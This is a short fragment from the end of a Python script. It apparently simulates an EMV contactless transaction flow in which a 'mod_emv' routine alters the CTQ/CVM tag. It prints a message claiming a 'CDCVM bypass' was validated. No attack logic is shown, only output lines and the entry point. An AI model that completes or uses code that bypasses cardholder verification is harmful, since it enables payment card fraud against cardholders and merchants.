        print(f"CTQ/CVM after mod: {hexlify(cvm_tlv['value']).decode().upper()}")
    print("Simulation complete: Validated mod_emv handling of real comms flow with CDCVM bypass.")
if __name__ == "__main__":
    simulate_transaction_flow()